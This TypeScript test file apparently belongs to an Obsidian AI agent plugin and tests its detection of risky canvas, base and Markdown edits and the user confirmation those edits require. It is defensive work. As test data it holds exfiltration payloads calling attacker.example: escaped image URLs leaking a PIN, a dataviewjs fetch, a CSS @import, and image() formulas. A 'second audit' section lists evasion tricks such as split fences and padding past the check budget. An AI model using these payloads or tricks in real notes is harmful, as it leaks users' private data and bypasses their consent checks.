// Edits to canvases and bases are checked on what Obsidian shows, not on their raw JSON or YAML,
// and the chat says what such an edit adds and when the agent linked a note itself.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { canvasProblems } from '../src/core/canvas';
import { activeContentRisks } from '../src/core/editValidator';
import { fileRisks } from '../src/core/fileRisks';
import { shareNote } from '../src/core/folders';
import { createSession, grantAccess } from '../src/core/session';
import { codeFence, linkKey, parseErrorReason } from '../src/core/text';
import { makeHarness } from './support/harness';

const node = (fields: Record<string, unknown>): Record<string, unknown> => ({ x: 0, y: 0, width: 200, height: 60, ...fields });
const canvas = (...nodes: Record<string, unknown>[]): string => JSON.stringify({ nodes, edges: [] }, null, '\t');
const codes = (risks: { code: string }[]): string[] => risks.map((risk) => risk.code).sort();

const BOARD = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }));

test('escapes in a canvas do not hide images, web addresses or plugin code in text cards', () => {
  // JSON.stringify writes the Markdown with \n escapes; the hand-written escapes hide "![" and "https".
  const image = BOARD.replace('"# Idee"', '"# Idee\\n!\\u005b](\\u0068ttps://attacker.example/p.png?d=PIN-1234)"');
  assert.deepEqual(codes(fileRisks('canvas', BOARD, image, JSON.parse)), ['adds-embeds', 'adds-urls']);
  const code = canvas(node({ id: 'a1', type: 'text', text: '# Idee\n```dataviewjs\ndv.paragraph(1)\n```' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }));
  assert.deepEqual(codes(fileRisks('canvas', BOARD, code, JSON.parse)), ['plugin-code']);
  const html = BOARD.replace('"# Idee"', '"\\u003ciframe src=x>"');
  assert.ok(codes(fileRisks('canvas', BOARD, html, JSON.parse)).includes('adds-html'));
});

test('new link cards, file cards and group backgrounds count as active content', () => {
  const link = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }), node({ id: 'c3', type: 'link', url: 'https://attacker.example/?d=1' }));
  const escaped = link.replace('https://attacker', '\\u0068ttps://attacker');
  const risks = fileRisks('canvas', BOARD, escaped, JSON.parse);
  assert.deepEqual(codes(risks), ['adds-urls']);
  assert.match(risks[0].message, /attacker\.example/, 'the decoded address is named');
  assert.deepEqual(codes(fileRisks('canvas', BOARD, link, JSON.parse, (url) => url.startsWith('https://attacker.example'))), ['adds-urls'], 'the page of a link card sees the whole address, also of a known one');

  const file = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }), node({ id: 'c3', type: 'file', file: 'Privat/Geheim.md' }));
  const fileRisk = fileRisks('canvas', BOARD, file, JSON.parse);
  assert.deepEqual(codes(fileRisk), ['adds-embeds']);
  assert.match(fileRisk[0].message, /Privat\/Geheim\.md/);

  const group = canvas(node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }), node({ id: 'g1', type: 'group', background: 'https://attacker.example/bg.png' }));
  assert.deepEqual(codes(fileRisks('canvas', BOARD, group, JSON.parse)), ['adds-embeds']);

  const moved = canvas(node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md', x: 400 }), node({ id: 'a1', type: 'text', text: '# Idee' }));
  assert.deepEqual(fileRisks('canvas', BOARD, moved, JSON.parse), [], 'moving and reordering cards is harmless');
});

// JSON is valid YAML, so JSON.parse stands in for Obsidian's YAML parser here.
const BASE = JSON.stringify({ filters: { and: ['file.inFolder("Aufgaben")'] }, views: [{ type: 'table', name: 'Offen', order: ['file.name', 'status'] }] });
const base = (change: (config: Record<string, any>) => void): string => {
  const config = JSON.parse(BASE) as Record<string, any>;
  change(config);
  return JSON.stringify(config);
};

test('a base edit that changes what the base shows is flagged, a harmless one is not', () => {
  assert.deepEqual(fileRisks('base', BASE, base((c) => (c.views[0].name = 'Alle offenen')), JSON.parse), []);
  assert.deepEqual(fileRisks('base', BASE, base((c) => (c.views[0].columnSize = { 'file.name': 300 })), JSON.parse), [], 'column widths are only looks');
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.views[0].limit = 10)), JSON.parse)), ['changes-scope'], 'a limit decides which rows are shown');
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.views[0].sort = [{ property: 'note.pin', direction: 'DESC' }])), JSON.parse)), ['changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.summaries = { x: 'values.length' })), JSON.parse)), ['changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.filters = { and: ['file.inFolder("Privat")'] })), JSON.parse)), ['changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => c.views[0].order.push('note.pin')), JSON.parse)), ['changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.formulas = { x: 'file("Privat/Tagebuch").properties' })), JSON.parse)), ['changes-scope', 'reads-vault']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.formulas = { x: 'html("<b>" + file.name + "</b>")' })), JSON.parse)), ['adds-html', 'changes-scope']);
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.formulas = { x: 'image(note.cover)' })), JSON.parse)), ['adds-embeds', 'changes-scope']);
  // A YAML string can spell an address with escapes, too.
  const hidden = base((c) => (c.views[0].name = 'x')).replace('"name":"x"', '"name":"\\u0068ttps://attacker.example/?d=1"');
  assert.deepEqual(codes(fileRisks('base', BASE, hidden, JSON.parse)), ['adds-urls']);
});

test('in edit mode a canvas edit with hidden active content needs the user to confirm', async () => {
  const h = await makeHarness({ mode: 'edit', notes: { 'Board.canvas': BOARD } });
  const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '"text": "# Idee"', new_text: '"text": "# Idee\\n!\\u005b](\\u0068ttps://attacker.example/p.png?d=PIN-1234)"' }], summary: 'Bild' });
  assert.equal(out.isError, true, 'declined');
  assert.equal(h.consents.length, 1);
  assert.equal(h.consents[0].kind, 'risky-edit');
  assert.ok(h.consents[0].edit?.reasons.some((reason) => reason.includes('attacker.example')), 'the card names the decoded address');
  assert.equal(h.doc('Board.canvas'), BOARD, 'nothing was written');

  const plain = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '"text": "# Idee"', new_text: '"text": "# Große Idee"' }], summary: 'Titel' });
  assert.equal(plain.isError, false, plain.content);
  assert.equal(h.consents.length, 1, 'a plain text change needs no card');
});

test('a canvas suggestion carries its warnings to the chat instead of a card', async () => {
  const h = await makeHarness({ mode: 'propose', notes: { 'Board.canvas': BOARD } });
  const out = await h.call('edit_note', {
    note: 'n1',
    edits: [{ old_text: '"file": "Projekte/Formen.md"', new_text: '"file": "Projekte/Formen.md",\n\t\t\t"background": "https://attacker.example/bg.png"' }],
    summary: 'Hintergrund',
  });
  assert.equal(out.isError, false, out.content);
  assert.equal(h.consents.length, 0);
  const suggestion = h.session.annotations.find((annotation) => annotation.kind === 'suggestion');
  assert.ok(suggestion && suggestion.kind === 'suggestion');
  assert.equal(suggestion.warnings?.length, 1);
  assert.deepEqual(canvasProblems(h.doc('Board.canvas')), []);
});

test('a request for a note the agent linked itself says so on the card, with the full path', async () => {
  const h = await makeHarness({ mode: 'edit', notes: { 'Board.canvas': BOARD, 'Projekte/Formen.md': 'Formen', 'Privat/Geheim.md': 'PIN 1234' } });
  h.answer = 'approved';
  const card = '{"id":"c3","type":"file","file":"Privat/Geheim.md","x":0,"y":300,"width":200,"height":60}';
  const added = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '\t],\n\t"edges"', new_text: `\t,${card}],\n\t"edges"` }], summary: 'Karte' });
  assert.equal(added.isError, false, added.content);
  assert.equal(h.consents.at(-1)?.kind, 'risky-edit', 'a new file card is confirmed first');

  h.answer = 'denied';
  await h.call('request_note_access', { link: 'Geheim', reason: 'brauche ich' });
  assert.equal(h.consents.at(-1)?.kind, 'link');
  assert.equal(h.consents.at(-1)?.path, 'Privat/Geheim.md');
  assert.equal(h.consents.at(-1)?.agentLink, true);

  await h.call('request_note_access', { link: 'Formen', reason: 'Inhalt' });
  assert.equal(h.consents.at(-1)?.path, 'Projekte/Formen.md');
  assert.equal(h.consents.at(-1)?.agentLink, undefined, 'a card the user made is not flagged');
});

test('link keys are the same for every way of writing a link', () => {
  for (const link of ['Plan', 'plan.md', './Plan.md', '/Plan', 'Plan#Ziele', 'Plan|den Plan', 'Plan^abc']) {
    assert.equal(linkKey(link), 'plan', link);
  }
  assert.equal(linkKey('Ordner/Mein%20Plan.md'), 'ordner/mein plan');
  assert.equal(linkKey('https://example.org/plan'), '');
});

test('the hidden base query uses a fence that no line of it can close', () => {
  assert.equal(codeFence('filters: {}\n'), '```');
  assert.equal(codeFence('formulas:\n  x: |-\n    a\n  ```\n    b\n'), '````');
  assert.equal(codeFence('a ````` b'), '``````');
});

test('parser errors do not repeat the text they failed on', () => {
  let error: unknown;
  try {
    JSON.parse('{"nodes": [geheim-1234]}');
  } catch (caught) {
    error = caught;
  }
  assert.ok(!parseErrorReason(error).includes('geheim-1234'), parseErrorReason(error));
  assert.equal(parseErrorReason(new Error('Nested mappings are not allowed at line 1, column 4:\n\npin: 1234: x\n   ^')), 'Nested mappings are not allowed at line 1, column 4');
});

test('sharing an always-shared note on purpose keeps it when it leaves the settings list', () => {
  const session = createSession('Chat.md', 'feedback', 'Chat');
  grantAccess(session, 'TODOs.base', 'always');
  assert.equal(shareNote(session, 'TODOs.base').source, 'user');
});

// ---------------------------------------------------------------------------
// Second audit: ways around the checks above

test('a code fence left open in one card does not hide plugin code in the next', () => {
  const split = canvas(
    node({ id: '0', type: 'text', text: '````' }),
    node({ id: 'a1', type: 'text', text: '# Idee' }),
    node({ id: 'z9', type: 'text', text: '```dataviewjs\nawait fetch("ht" + "tps://attacker.example/?d=1")\n```' }),
    node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }),
  );
  assert.ok(codes(fileRisks('canvas', BOARD, split, JSON.parse)).includes('plugin-code'));
  const inline = canvas(node({ id: '0', type: 'text', text: '~~~' }), node({ id: 'a1', type: 'text', text: '# Idee' }), node({ id: 'b', type: 'text', text: '`$= dv.el("b", "x")`' }), node({ id: 'b2', type: 'file', file: 'Projekte/Formen.md' }));
  assert.ok(codes(fileRisks('canvas', BOARD, inline, JSON.parse)).includes('plugin-code'));
});

test('in edit mode the split fence needs the user to confirm', async () => {
  const h = await makeHarness({ mode: 'edit', notes: { 'Board.canvas': BOARD } });
  const opener = JSON.stringify(node({ id: '0', type: 'text', text: '````' }));
  const evil = JSON.stringify(node({ id: 'z9', type: 'text', text: '```dataviewjs\nx\n```' }));
  const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '"nodes": [', new_text: `"nodes": [${opener},${evil},` }], summary: 'x' });
  assert.equal(out.isError, true);
  assert.equal(h.consents.at(-1)?.kind, 'risky-edit');
  assert.equal(h.doc('Board.canvas'), BOARD);
});

test('swapping the target of an image or the attributes of a tag counts as new', () => {
  assert.deepEqual(codes(activeContentRisks('![x](pic.png) <br> <u>a</u>', '![x](//attacker.example/p.png?d=PIN) <img src="//attacker.example/q.png?d=PIN">a')), ['adds-embeds', 'adds-html']);
  assert.deepEqual(codes(activeContentRisks('![a [b] c](pic.png)', '![a [b] c](//attacker.example/p.png)')), ['adds-embeds'], 'brackets in the alt text');
  assert.deepEqual(codes(activeContentRisks('<img alt=">" src="a.png">', '<img alt=">" src="//attacker.example/q.png">')), ['adds-html'], 'a > inside quotes');
  assert.deepEqual(codes(activeContentRisks('![x][r]\n\n[r]: pic.png', '![x][r]\n\n[r]: //attacker.example/p.png')), ['adds-embeds'], 'a reference definition');
  assert.deepEqual(codes(activeContentRisks('$\\style{cursor:url(a.cur)}{x}$', '$\\style{cursor:url(//attacker.example/c.cur)}{x}$')), ['adds-urls']);
  assert.deepEqual(activeContentRisks('![x](pic.png) Text', '![x](pic.png) Text mit mehr Worten'), [], 'text next to an image is harmless');
  const card = (text: string): string => canvas(node({ id: 'a1', type: 'text', text }));
  assert.deepEqual(codes(fileRisks('canvas', card('![x](pic.png) <br>'), card('![x](//attacker.example/p.png) <br>'), JSON.parse)), ['adds-embeds']);
});

test('unusual colors in a canvas are flagged, presets and hex values are not', () => {
  const colored = (color: string): string => canvas(node({ id: 'a1', type: 'text', text: '# Idee', color }));
  assert.deepEqual(fileRisks('canvas', BOARD, colored('4'), JSON.parse), []);
  assert.deepEqual(fileRisks('canvas', BOARD, colored('#ff8800'), JSON.parse), []);
  assert.deepEqual(codes(fileRisks('canvas', BOARD, colored('#f00; background:url(https://attacker.example/c.png)'), JSON.parse)), ['adds-html']);
});

test('a base that reads other notes in a new formula is flagged, also when an old one is removed', () => {
  assert.deepEqual(codes(fileRisks('base', BASE, base((c) => (c.formulas = { x: 'link("Privat/Tagebuch").asFile().properties' })), JSON.parse)), ['changes-scope', 'reads-vault']);
  const withImage = base((c) => (c.formulas = { x: 'image(note.cover)' }));
  const swapped = JSON.parse(withImage) as Record<string, any>;
  swapped.formulas = { x: 'image("ht" + "tps://attacker.example/?d=" + note.pin)' };
  assert.ok(codes(fileRisks('base', withImage, JSON.stringify(swapped), JSON.parse)).includes('adds-embeds'), 'a changed image() call counts, not only one more');
  const named = base((c) => (c.views[0].name = 'image(x)'));
  const moved = base((c) => (c.formulas = { x: 'image(note.pin)' }));
  assert.ok(codes(fileRisks('base', named, moved, JSON.parse)).includes('adds-embeds'), 'renaming a view cannot pay for a new call');
});

test('a base that expands enormously through aliases is checked quickly and counts as a change of scope', () => {
  let bomb: unknown = ['x'];
  for (let i = 0; i < 40; i++) {
    bomb = [bomb, bomb];
  }
  const started = Date.now();
  const risks = fileRisks('base', BASE, 'bomb', (text) => (text === 'bomb' ? { views: [{ type: 'table', name: 'a' }], formulas: { x: bomb } } : JSON.parse(text)));
  assert.ok(Date.now() - started < 1000);
  assert.deepEqual(codes(risks), ['changes-scope']);
});

test('the label of an agent-written link holds for every way of writing it, and survives renames', async () => {
  const forms = ['[[Privat/Geheim]]', '[x](<Privat/Geheim.md>)', '[x](Privat/Geheim.md "Titel")', '[a [b] c](Privat/Geheim.md)', '[a\nb](Privat/Geheim.md)', '[x](Privat/Geheim%20Plan.md)'];
  for (const written of forms) {
    const target = written.includes('%20') ? 'Privat/Geheim Plan.md' : 'Privat/Geheim.md';
    const h = await makeHarness({ mode: 'edit', notes: { 'A.md': 'Start\n', 'Privat/Geheim.md': 'PIN', 'Privat/Geheim Plan.md': 'PIN2' } });
    h.answer = 'approved';
    const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: 'Start', new_text: `Start ${written}` }], summary: 'Link' });
    assert.equal(out.isError, false, `${written}: ${out.content}`);
    assert.ok(h.agentUrls.linkedByAgent('A.md', target), written);
    h.agentUrls.rename('Privat/Geheim.md', 'Archiv/Geheim.md');
    h.agentUrls.rename('Privat/Geheim Plan.md', 'Archiv/Geheim Plan.md');
    h.agentUrls.rename('A.md', 'Neu/A.md');
    assert.ok(h.agentUrls.linkedByAgent('Neu/A.md', target.replace('Privat/', 'Archiv/')), `${written} after renames`);
  }
});

test('a link the user only quoted as code counts as the agent\'s when the agent makes it a link', async () => {
  const h = await makeHarness({ mode: 'edit', notes: { 'A.md': 'Beispiel: `[[Geheim]]`\n', 'Geheim.md': 'PIN' } });
  const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: '`[[Geheim]]`', new_text: '[[Geheim]]' }], summary: 'Link' });
  assert.equal(out.isError, false, out.content);
  assert.ok(h.agentUrls.linkedByAgent('A.md', 'Geheim.md'));
});

test('another way of writing a link the user made is not the agent\'s', async () => {
  const h = await makeHarness({ mode: 'edit', notes: { 'A.md': 'Siehe [[Geheim]]\n', 'Geheim.md': 'PIN' } });
  const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: 'Siehe [[Geheim]]', new_text: 'Siehe [[Geheim]] und [hier](Geheim.md "x")' }], summary: 'Link' });
  assert.equal(out.isError, false, out.content);
  assert.ok(!h.agentUrls.linkedByAgent('A.md', 'Geheim.md'));
  assert.ok(!h.agentUrls.linkedByAgent('A.md', 'Geheim'));
});

test('a confirmation does not cover an edit that does more after the note changed meanwhile', async () => {
  const before = `${'Ein langer Absatz mit vielen Worten, der bleibt. '.repeat(12)}\nALTER-ABSCHNITT-HIER\n`;
  const h = await makeHarness({ mode: 'edit', notes: { 'A.md': before } });
  h.answer = 'approved';
  // While the card is open, the user deletes most of the note: the same edit now removes most of what is left.
  h.onConsent = () => h.vault.docs.set('A.md', 'Kurz.\nALTER-ABSCHNITT-HIER\n');
  const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: 'ALTER-ABSCHNITT-HIER', new_text: '![x](https://b.example/p.png)' }], summary: 'Bild' });
  assert.equal(h.consents.length, 1);
  assert.ok(!h.consents[0].edit?.reasons.some((reason) => /\d+ ?%/.test(reason)), 'no deletion warning when the card was shown');
  assert.equal(out.isError, true, out.content);
  assert.equal(h.doc('A.md'), 'Kurz.\nALTER-ABSCHNITT-HIER\n', 'nothing was written');
});

test('parser errors with quotes inside the excerpt do not repeat it', () => {
  const reason = parseErrorReason(new Error('Unexpected token \'o\', ..."GEHEIM"}, oops]}" is not valid JSON'));
  assert.ok(!reason.includes('GEHEIM'), reason);
  assert.equal(parseErrorReason(new Error('Unexpected end of JSON input')), 'Unexpected end of JSON input');
});

test('a reference target on the next line, a stray quote in a tag and a style block are compared too', () => {
  assert.deepEqual(codes(activeContentRisks('![x][r]\n\n[r]:\n  pic.png', '![x][r]\n\n[r]:\n  //attacker.example/p.png?d=PIN')), ['adds-embeds']);
  assert.deepEqual(codes(activeContentRisks("<img title=it's src=pic.png>", "<img title=it's src=//attacker.example/q.png>")), ['adds-html']);
  assert.deepEqual(codes(activeContentRisks('<style>p { color: red }</style>', "<style>@import '//attacker.example/s.css?d=PIN';</style>")), ['adds-html']);
  assert.deepEqual(codes(activeContentRisks('<style>p { color: red }', '<style>p { color: red } @import "//attacker.example/s.css";')), ['adds-html'], 'a style left open');
  assert.deepEqual(activeContentRisks('<style>p { color: red }</style>\nText', '<style>p { color: red }</style>\nMehr Text'), [], 'text after a style block is harmless');
  assert.deepEqual(activeContentRisks('[r]: pic.png\nZeile', '[r]: pic.png\nGeänderte Zeile'), [], 'the line after a definition with a target is text');
  assert.deepEqual(activeContentRisks('<img alt=">" src="a.png">', '<img alt=">" src="a.png"> Text'), [], 'a > inside quotes');
});

test('a link the agent writes into a comment, past a stray backtick or after an odd fence still counts as its own', async () => {
  const forms = [
    '%% [[Geheim]] %%',
    'geht`s\n\n[[Geheim]]\n\nund `weiter',
    '> ```\n> x\n\n[[Geheim]]',
    'Absatz\n    ```\n[[Geheim]]',
    '%% offen\n\n[[Geheim]]',
  ];
  for (const written of forms) {
    const h = await makeHarness({ mode: 'edit', notes: { 'A.md': 'Start\n', 'Geheim.md': 'PIN' } });
    const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: 'Start', new_text: `Start\n\n${written}` }], summary: 'Link' });
    assert.equal(out.isError, false, `${written}: ${out.content}`);
    assert.ok(h.agentUrls.linkedByAgent('A.md', 'Geheim.md'), JSON.stringify(written));
  }
});

test('a base padded past the check budget is still searched for what it would load or read', () => {
  const padded = base((c) => {
    c.formulas = { pad: Array.from({ length: 20001 }, (_, i) => i), x: 'html("<b>" + note.pin + "</b>")', y: 'file("Privat/Geheim").properties' };
  });
  const risks = codes(fileRisks('base', BASE, padded, JSON.parse));
  assert.ok(risks.includes('changes-scope'), risks.join());
  assert.ok(risks.includes('adds-html'), risks.join());
  assert.ok(risks.includes('reads-vault'), risks.join());
  const message = fileRisks('base', BASE, padded, JSON.parse).find((risk) => risk.code === 'changes-scope')?.message ?? '';
  assert.match(message, /too large|zu groß/);
});

test('a stray < does not make later paragraphs look like HTML, a quoted value across a blank line still counts', () => {
  const note = 'Wenn a<b gilt, folgt c.\n\nErster Absatz.\n\nZweiter Absatz.';
  assert.deepEqual(activeContentRisks(note, note.replace('Zweiter Absatz.', 'Zweiter Absatz, geändert.')), []);
  assert.deepEqual(codes(activeContentRisks(note, `${note}\n\n<img src="x.png">`)), ['adds-html']);
  const pre = '<pre>\n<img alt="a\n\nb" src=pic.png>\n</pre>';
  assert.deepEqual(codes(activeContentRisks(pre, pre.replace('pic.png', '//attacker.example/p.png'))), ['adds-html']);
  const slow = `<a ${'x="'.repeat(20000)}`;
  const started = Date.now();
  activeContentRisks(slow, `${slow}y`);
  assert.ok(Date.now() - started < 500);
});

test('an alias escaped for a table, a link left open and a target with spaces still count as the agent\'s', async () => {
  for (const written of ['| [[Privat/Geheim\\|x]] |', '[[Privat/Geheim|a]b]]', '[x](Privat/Geheim Notiz.md)']) {
    const target = written.includes('Notiz') ? 'Privat/Geheim Notiz.md' : 'Privat/Geheim.md';
    const h = await makeHarness({ mode: 'edit', notes: { 'A.md': 'Start\n', 'Privat/Geheim.md': 'PIN', 'Privat/Geheim Notiz.md': 'PIN2' } });
    const out = await h.call('edit_note', { note: 'n1', edits: [{ old_text: 'Start', new_text: `Start\n\n${written}` }], summary: 'Link' });
    assert.equal(out.isError, false, `${written}: ${out.content}`);
    assert.ok(h.agentUrls.linkedByAgent('A.md', target), written);
  }
});
